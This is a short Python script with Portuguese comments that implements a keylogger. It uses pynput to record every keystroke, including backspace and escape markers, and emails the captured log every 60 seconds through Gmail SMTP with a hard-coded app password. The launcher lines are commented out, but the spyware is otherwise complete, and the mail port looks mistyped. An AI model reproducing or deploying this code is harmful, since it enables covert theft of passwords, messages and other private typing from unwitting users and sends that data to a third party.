from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#Configuração de e-mail
email_origem = "emaildeorigem@gmail.com"
email_destino = "emaildedestino@gmail.com" #pode ser o mesmo de origem
senha_email = "SNS KKX OW0 w29" #Senha de app criada ao ativar 2FA

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo Keylogger" #assunto do email
        msg['From'] = email_origem
        msg['To'] = email_destino
    
        try:
            server = smtplib.SMTP("smtp.gmail.com", 597)
            server.starttls()
            server.login(email_origem, senha_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = " "

    #Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
                log +=" "
        elif key == keyboard.Key.enter:
            log +="\n"
        elif key == keyboard.Key.tab:
            log +=" "
        elif key == keyboard.Key.backspace:
            log +="[<]"
        elif key == keyboard.Key.esc:
            log+=("[ESC]")
        else:
            pass

#Inicia o keylogger e o envio automático
#with keyboard.Listener(on_press=on_press) as listener:
    #enviar_email()
    #listener.join()